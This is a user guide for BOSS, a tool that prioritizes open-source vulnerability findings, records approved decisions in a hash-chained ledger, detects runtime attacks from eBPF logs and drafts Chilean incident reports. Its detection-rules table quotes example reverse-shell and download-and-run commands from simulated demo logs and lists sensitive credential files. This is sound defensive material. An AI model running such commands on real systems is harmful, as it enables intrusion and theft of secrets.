# BOSS: user guide

Guía de uso de BOSS, en inglés, con las etiquetas de la interfaz en español. Actualizada el 22-12-2026.

## What BOSS does

BOSS (Bitácora Open Source Software) turns scanner alerts about open source components into decisions with evidence. It takes exports from Trivy, Snyk, Dependabot, npm audit and pip-audit, groups them into one finding per vulnerability and app, and uses eBPF logs from Cilium Tetragon to show whether the vulnerable component is actually loaded in memory.

Each finding gets a priority (CISA SSVC with KEV, EPSS, CVSS and eBPF) and a deadline. People record decisions (investigate, patch, mitigate, accept the risk) that need approval when the vulnerability stays in place. Every step goes into an append-only ledger with a SHA-256 hash chain. When eBPF shows attack behavior, BOSS links it to the likely vulnerable component, and an incident starts the Ley 21.663 reporting clocks.

The app’s screens are in Spanish. This guide quotes their labels as they appear, for example «Registrar decisión». The sections follow the order you would use the app in: set it up, load data, prioritize, decide, prove it, respond to incidents.

## Install and start

The fastest way to run BOSS is Docker Compose, which starts PostgreSQL 16, the API and the web app together.

```bash
git clone https://github.com/Nevile8/BOSS.git && cd BOSS
cp .env.example .env      # optional: change passwords and the secret key
docker compose up --build
```

Open http://localhost:8080 and sign in as the initial administrator: `admin@boss.local` with password `boss-admin-2026`. Change it in «Mi cuenta», or set `BOSS_ADMIN_PASSWORD` before the first start.

### Local development without Docker

You need Python 3.13, Node 22 and PostgreSQL 16 with a database `boss` (user and password `boss`).

```bash
cd backend
pip install -r requirements-dev.txt
alembic upgrade head
uvicorn app.main:app --reload          # API on http://localhost:8000 (docs at /docs)

cd frontend                            # in another terminal
npm install
npm run dev                            # web app on http://localhost:5173
```

### Windows executable (BOSS.exe)

For demos and single-user use there is a single `BOSS.exe` that needs no Docker, PostgreSQL or Python. It contains the API, the screens and a local SQLite database.

1. Download `BOSS.exe` from the GitHub release, or from the `BOSS-windows` artifact of the latest «Ejecutable de escritorio» run in the repository's Actions tab.
2. Double-click it. The first time, Windows SmartScreen warns that the program is not signed: choose «Más información» (More info) and then «Ejecutar de todas formas» (Run anyway).
3. A console window shows the address (http://127.0.0.1:8765 by default) and BOSS opens in the browser. Sign in as administrator and load a demo dataset.
4. To stop BOSS, close the console window.

Data lives in `%LOCALAPPDATA%\BOSS` (`boss.db` and the session key); deleting that folder resets BOSS. Options: `BOSS.exe --port 9000`, `--data <folder>`, `--no-browser`. Pushing a tag such as `v1.0.0` publishes a GitHub release with `BOSS.exe` attached.

### Load demo data

As administrator, open «Datos de demostración» in the sidebar and click the button of a dataset twice (the second click confirms). Loading replaces the inventory, findings, decisions and incidents. The ledger and the audit log are kept, because they are append-only.

| Dataset | What it contains | Best for |
| --- | --- | --- |
| Banco Austral (simulado) | A fictitious bank: 4 services (2 essential), 8 apps, 9 people, Trivy, Snyk and Dependabot exports (22 findings), one day of eBPF with a Log4Shell attack on `pagos-api`, 4 decisions and incident INC-2026-001 already running | The full story: priorities, approvals, evidence and an incident with live clocks |
| Laboratorio OWASP (datos reales) | OWASP Juice Shop and PyGoat with real npm audit and pip-audit output (239 findings), one day of eBPF with a YAML deserialization attack on PyGoat | Real scanner volume, and declaring an incident live from an alert |

With demo data loaded, the login screen lists the demo people so you can enter as any role in one click. Their password is `boss-demo-2026`.

### Settings you may change

| Variable | Default | Use |
| --- | --- | --- |
| `BOSS_SECRET_KEY` | example key | Signs sessions. Change it anywhere other than your own computer |
| `BOSS_DEMO_MODE` | `true` | Enables demo datasets, the demo users on the login screen and the ledger tamper demo |
| `BOSS_ENRICH_ONLINE` | `true` | Looks up OSV.dev, CISA KEV and FIRST EPSS online. With `false`, BOSS uses the bundled caches |
| `BOSS_COOKIE_SECURE` | `false` | Set to `true` when BOSS is served over HTTPS |
| `BOSS_TIMEZONE` | `America/Santiago` | Time zone used in the ANCI and CMF report drafts |
| `BOSS_TOKEN_MINUTES` | `480` | Session length |

## Roles

Every person has exactly one of five roles. Everyone can read the inventory, findings, ledger, incidents and dashboard; the roles decide who can change things.

| Role (as shown) | Can do | Demo person (Banco Austral) |
| --- | --- | --- |
| Administración | Everything: users and roles, demo data, priority policy, organization profile, audit log, ledger tamper demo | `admin@boss.local` |
| Analista de seguridad | Edit apps and services, import data, refresh threat feeds, change finding status, propose any decision, declare and run incidents | Ignacio Reyes |
| Dueño de aplicación | Propose decisions and move findings to «Investigando» or «Parchado», only for their own apps | Camila Rojas (pagos-api and Pagos apps) |
| Aprobador | Approve or reject mitigations and risk acceptances where they were chosen as approver | Daniela Vera, Rodrigo Pizarro (CISO) |
| Auditor | Read everything, including the audit log; export evidence | Paula Contreras |

Two rules enforce separation of duties. The person who proposes a decision can never approve it, and the approver must have the Aprobador role. Administration manages users in «Usuarios y roles»: create, change role, deactivate, reset password.

## Inventory: services and apps

The inventory tells BOSS what each finding affects. A service is a business capability (Pagos, Canal digital); an app is a deployable piece that belongs to one service and has an owner.

1. In «Servicios», create each service and tick «Esencial» if it is an essential service under Ley 21.663. Essential services raise the priority of their apps and shorten incident deadlines for an OIV.
2. In «Aplicaciones», add each app with its service, owner, environment, language and whether it faces the Internet. These fields feed the SSVC mission impact.
3. Fill the matching fields so imports find the app on their own: repository (Dependabot), image repository (Trivy), project name (Snyk), and Kubernetes namespace and workload (eBPF).

To load many apps at once, use «Importar CSV» in «Aplicaciones». The columns are `nombre, servicio, servicio_esencial, dueno_correo, equipo, ambiente, lenguaje, version, repositorio, namespace, workload, imagen, expuesta_internet, descripcion`; services that do not exist are created. «Exportar CSV» downloads the same format. An app without an owner shows a warning on Home, because nobody would receive its alerts.

## Importing scanner exports and eBPF logs

In «Importar datos» you drop a file and BOSS detects its format. Analysts and administration can import; everyone can see the history and download each original file, which is stored compressed with its SHA-256.

| Format | How to produce it | How BOSS finds the app |
| --- | --- | --- |
| Trivy | `trivy image -f json -o trivy.json <image>` | Image repository |
| Snyk | `snyk test --json > snyk.json` | `projectName` |
| Dependabot | `gh api repos/<org>/<repo>/dependabot/alerts > dependabot.json` | Repository |
| npm audit | `npm audit --json > npm-audit.json` (attach `package-lock.json` for exact versions) | You pick the app |
| pip-audit | `pip-audit -r requirements.txt -f json > pip-audit.json` | You pick the app |
| eBPF log | Cilium Tetragon JSONL with `security_file_open` and `tcp_connect` policies | Pod label `app`, workload, image or namespace |

Each alert is normalized to a CVE (or GHSA) and a package URL. The same vulnerability in the same package and app becomes one finding, even when three scanners report it. Missing severity and CVSS are filled from OSV.dev, and KEV and EPSS from CISA and FIRST.

An eBPF log does two things. First, every finding of the matching apps becomes «Cargado en memoria» (a process opened the component’s file), «No cargado» or «Sin dato» (static Go binary or no log). «Ejecución (eBPF)» shows this per app. Second, BOSS looks for attack behavior in the same log and creates alerts in «Incidentes» (see the incidents section).

Re-importing a scanner is a re-scan for that source. Findings it no longer reports close on their own, findings marked patched that it still reports reopen, and new ones appear. The demo file `backend/app/demo/files/banco-austral/export-trivy-reescaneo.json` shows all three cases live.

## Findings, priority and deadlines

«Hallazgos» lists one row per vulnerability and app, sorted by priority. The strip at the top filters by SSVC action; the filters below search by CVE, package or app and narrow by status, app, deadline, severity, eBPF, essential service and scanner. Click a row to open its detail.

### How the priority is set

BOSS runs the official CISA SSVC decision tree and then adjusts it with eBPF. «Priorización» shows the tree, the feeds and the policy.

| SSVC input | Comes from |
| --- | --- |
| Exploitation | Active if the CVE is in CISA KEV; public PoC if EPSS is at least 0.10; otherwise none |
| Automatable | CVSS vector network, low complexity, no privileges, no user interaction |
| Technical impact | Total if CVSS confidentiality and integrity are both high |
| Mission and well-being | High for an essential service in production; medium for essential, or Internet-facing in production; low otherwise |

The result is one of four actions: Act, Attend, Track\* or Track. If eBPF never saw the component loaded, the action drops one level, but a KEV finding never drops below Attend. A score from 0 to 100 (severity × threat × reachability × asset) orders findings within an action.

| Action | Default deadline |
| --- | --- |
| Act | 1 day |
| Attend | 7 days |
| Track\* | 30 days |
| Track | 60 days, or 90 if never loaded |

The deadline badge reads «A tiempo», «Por vencer» or «Vencido», and after a decision «Atendido», «Cumplido» or «Fuera de plazo». The «Por qué esta prioridad» panel in the detail explains each input in words. Administration can change deadlines, weights, the EPSS threshold and the KEV minimum in «Política de plazos y pesos»; analysts can press «Actualizar KEV y EPSS».

### Lifecycle

A finding moves through these statuses: Nuevo → Investigando → Parchado or Cerrado, and Reabierto when it comes back. Mitigado and Riesgo aceptado are only reachable through an approved decision. In the detail, «Cambiar estado» moves it directly; closing or reopening by hand needs a note. Every change appears in «Historia» and in the ledger.

## Decisions, approvals and evidence

### Record a decision

Open a finding and press «Registrar decisión». Choose the kind, write the reason (at least 15 characters; quick phrases are offered), tick the other apps with the same vulnerability that it covers, and pick the responsible person.

| Kind | Needs approval | Finding becomes | Review date |
| --- | --- | --- | --- |
| Investigar | No, applies at once | Investigando | None |
| Parchar | No, applies at once | Parchado | None |
| Mitigar | Yes, by the chosen approver | Mitigado | Required, at most 180 days |
| Aceptar el riesgo | Yes, by the chosen approver | Riesgo aceptado | Required, at most 365 days |

BOSS saves a snapshot of the evidence at that moment: the eBPF status with the hash of the event and of the log, the priority and the scanners. On the review date the decision expires, the finding reopens, its deadline runs again and the owner, responsible and approver get a notice.

### Approve or reject

The approver sees the request under «Esperan tu aprobación» in «Bitácora de decisiones», on Home under «Para ti», and in «Avisos». «Aprobar» applies the decision; «Rechazar» leaves the finding as it was. Both take an optional note and go into the ledger.

### The ledger and its hash chain

Every proposal, approval, rejection, expiry, status change, incident step and demo load is appended to the ledger with the server time. Each entry stores the SHA-256 of the previous one, and the database refuses any UPDATE or DELETE on that table.

In «Bitácora de decisiones», the tab «Cadena de hashes» lists entries with their hashes. «Verificar integridad» recomputes the whole chain and marks the first broken entry. In demo mode, administration can press «Simular alteración» to change an entry behind the trigger’s back, see verification fail, and then «Restaurar» it.

### Evidence pack

The tab «Paquete de evidencia» exports decisions and ledger entries as PDF or JSON, filtered by CVE, app or period. The pack includes the head of the chain and a short Python script so an auditor can verify it without BOSS.

### Were we exposed?

When a new vulnerability is announced, open «¿Estuvimos expuestos?» and type a CVE, GHSA or package name. BOSS answers by service: which apps have it, whether eBPF saw it loaded, the exposure window and the latest decision. Every query is written to the audit log.

## Incidents and the ANCI early warning

### Suspicious runtime events

Every imported eBPF log is checked for attack behavior. BOSS follows each process back to the app process that started it and groups the steps of one chain into a single alert under «Eventos sospechosos en ejecución» in «Incidentes». Analysts, administration and the app owner get a notice.

| Rule | Severity | Example from the demos |
| --- | --- | --- |
| LDAP or RMI connection to the Internet (ports 389, 636, 1389, 1099) | Crítica | The JVM of `pagos-api` connects to 203.0.113.45:1389 |
| The app launched a shell | Alta | `java` starts `sh -c curl … \| sh`; PyGoat’s Python starts `sh` |
| Network tool inside the container (`nc`, `ncat`, `socat`, `telnet`) | Alta | `nc 198.51.100.23 4444 -e /bin/sh` |
| Connection to a reverse-shell port (4444, 1337, 31337, 9001…) | Alta | `nc` connects to port 4444 |
| Sensitive file read (`/etc/shadow`, service account token, `/root/.ssh`) | Alta | None in the demos |
| `/etc/passwd` read by a shell or tool; download from a shell; connection from a process a shell started | Media | `sh` reads `/etc/passwd`; `curl` downloads `x.sh` |

Internal traffic (10.x, 172.16–31.x, 192.168.x) never raises an alert on its own. Each step keeps the SHA-256 of its exact log line, so the alert can be matched against the uploaded file.

Each alert lists the vulnerable component that most likely explains it, with a reason and a confidence level:

- **High:** a known signature (the JVM opening LDAP points to `log4j-core`), or a library file the same process opened just before the first step (PyGoat opened `yaml/constructor.py`, which points to `pyyaml`).
- **Medium:** a library known for remote code execution in that runtime.
- **Low:** no signature; the loaded findings with the highest priority in that app.

On an alert, «Declarar incidente» opens a form with title, description and linked findings already filled in, and «Descartar (falso positivo)» asks for a reason that goes into the ledger.

### Declare an incident and run the clocks

In the declare form, «Toma de conocimiento» is the moment the organization learned of the incident. It defaults to now and can be earlier, but never in the future or more than 30 days back. All deadlines run from that moment and are computed on the server; the screen only shows a live countdown synced to the server’s clock.

| Milestone | Deadline | Applies to |
| --- | --- | --- |
| Aviso a la CMF | 30 minutes | Banks and other CMF-supervised entities (sector «Banca y servicios financieros») |
| Alerta temprana a ANCI | 3 hours | Everyone (Ley 21.663, art. 9 a) |
| Segundo reporte | 72 hours, or 24 hours for an OIV when an essential service is affected | Everyone (art. 9 b) |
| Plan de acción | 7 days | Only operators of vital importance (OIV) (art. 9 c) |
| Informe final | 15 days from the early warning | Everyone (art. 9 d) |

Each milestone card turns amber at «Por vencer» (last quarter of its window or last hour) and red at «Vencido». Responders get one notice when it is about to expire and another when it expires. When a report has been sent through the official channel, press «Registrar envío» on its card and enter the send time and the reference number the platform gave you. A report registered after its deadline shows «Enviado fuera de plazo».

The incident moves between Abierto, Contenido and Cerrado with a note each time. It cannot be closed until the early warning and the second report are registered. Declaring, each send and each status change go into the ledger.

### The early-warning draft

On the incident page, «Borrador de alerta temprana para ANCI» offers «Ver borrador» and downloads in Markdown, TXT and PDF. The draft has nine parts: reporting entity and contact, incident, affected assets, indicators of compromise (IPs, ports, commands, files), the eBPF timeline with event hashes, linked vulnerabilities with KEV and EPSS, earlier decisions on those CVEs, the reporting deadlines, and evidence integrity (SHA-256 of the eBPF log, ledger head and a fresh chain check). Times are in Chile time with the UTC offset. Each download is written to the audit log.

BOSS does not send anything to ANCI or the CMF. The draft is for a person to review and paste into the official platform.

### Organization profile

The deadlines depend on who the organization is. In «Perfil para los reportes» at the bottom of «Incidentes», administration sets the organization name, sector, whether it is an OIV and the contact for reports. Each incident keeps a copy of the profile it was declared with.

## Home, notices and administration

### Home dashboard

«Inicio» is the daily starting point. Open incidents appear first as red banners with the next deadline counting down. Below them:

| Card | Meaning |
| --- | --- |
| Abiertos | Findings in Nuevo, Investigando or Reabierto; the note counts the mitigated or risk-accepted ones |
| Plazo vencido | Active findings past their deadline; the note counts those about to expire |
| Sin decisión | Open findings without a pending, approved or applied decision |
| Cargados en servicio esencial | Open findings that eBPF saw loaded in an app of an essential service |
| En CISA KEV | Open findings with confirmed exploitation |
| MTTR | Average days from detection to resolution, over resolved findings |
| Eventos eBPF sin revisar | Runtime alerts not yet declared or dismissed |

«Para ti» changes with the person: decisions waiting for your approval, findings assigned to you (apps you own, or decisions where you are responsible), deadlines about to expire (only your apps for an app owner), and approved decisions whose review date is within 14 days. «Lo más urgente» shows the top findings by priority and a bar per service with open findings and those in Act.

### Notices

«Avisos» at the top of the sidebar shows a counter of unread notices: approval requests, resolved decisions, expiries, new runtime alerts, declared incidents and incident deadlines. Opening the panel marks them read; each one links to the right screen.

### Administration

- «Usuarios y roles»: create people, change roles, deactivate accounts and reset passwords. BOSS never lets the last active administrator be removed.
- «Registro de auditoría» (administration and auditor): logins, imports, inventory changes, exports, exposure queries and incident actions, with IP.
- «Priorización»: the deadline and weight policy, and a reset to defaults.
- «Perfil para los reportes» in «Incidentes»: sector, OIV and contact.
- «Datos de demostración» (demo mode only): load or empty a dataset.

## Presentation demo script (about 15 minutes)

Load Banco Austral as administration just before you present, so incident INC-2026-001 starts with about 1 h 40 min left on its early warning. Keep a second browser window ready for the approver.

1. **Home as the analyst (2 min).** Sign in as Ignacio Reyes. Point at the incident banner and its countdown, then the cards: 20 open findings, 8 loaded in an essential service, 5 in KEV. Say: BOSS answers what to do today, not just how many alerts there are.
2. **One finding, end to end (3 min).** Open «Hallazgos», filter by Act and open Log4Shell in `pagos-api`. Show «Por qué esta prioridad» (KEV, EPSS, CVSS vector, essential service) and the eBPF evidence: `log4j-core` opened in memory, with the event’s hash.
3. **Noise reduction (1 min).** Open «Ejecución (eBPF)». Show how many findings are present but never loaded, and that they get a longer deadline.
4. **A decision with separation of duties (3 min).** As the analyst, register «Aceptar el riesgo» on a finding that is not loaded and choose Rodrigo Pizarro as approver. In the second window, sign in as Rodrigo, see it in «Para ti» and approve it.
5. **Tamper-evident ledger (2 min).** As administration, open «Bitácora de decisiones», tab «Cadena de hashes». Press «Verificar integridad» (green), «Simular alteración» (red, with the broken entry), then «Restaurar». Download the evidence pack PDF.
6. **The incident (3 min).** Open INC-2026-001. Show the CMF notice already sent, the early warning counting down and the 24-hour second report (OIV with an essential service). Press «Ver borrador» and download the PDF. Register the early warning with a reference number and watch the card turn green.
7. **Live detection (1 min, optional).** Load Laboratorio OWASP, sign in as its analyst, open «Incidentes» and show the PyGoat reverse shell linked to `pyyaml` with high confidence. Press «Declarar incidente»: the clocks start at 3 h and 72 h, because this organization is not an OIV.

If something goes wrong mid-demo, reload the dataset; it takes about five seconds.

## Troubleshooting and known limits

| Symptom | Cause and fix |
| --- | --- |
| An import says it cannot find the app | Fill the app’s repository, image, Snyk project or namespace and workload in «Aplicaciones», or pick the app by hand (npm audit, pip-audit) |
| An eBPF import leaves pods unmatched | The import result lists them; add the pod’s `app` label, workload or image to the app |
| Severity or CVSS shows as unknown | OSV.dev was not reachable; set `BOSS_ENRICH_ONLINE=true` with Internet access and press «Actualizar KEV y EPSS» |
| Sign-in blocked for a few minutes | Five failed attempts per IP and email within five minutes; wait or have administration reset the password |
| A button is missing | Your role cannot use it; see the roles table |
| «Verificar integridad» shows a broken chain | Someone changed the ledger outside BOSS. In demo mode press «Restaurar»; otherwise keep the evidence and investigate |

Known limits:

- eBPF only sees what ran during the log window. A component marked not loaded may load on a rare code path, which is why a person makes the decision and it is recorded.
- Runtime detection uses fixed rules. It catches common exploitation patterns, not every attack, and a legitimate maintenance shell will need to be dismissed with a reason.
- The demo eBPF logs are simulated in Tetragon’s real format; the Laboratorio scanner exports are real output.
- BOSS drafts the ANCI and CMF reports but does not submit them; deadlines follow Ley 21.663 art. 9 and should be checked against the current regulation and the ANCI platform.
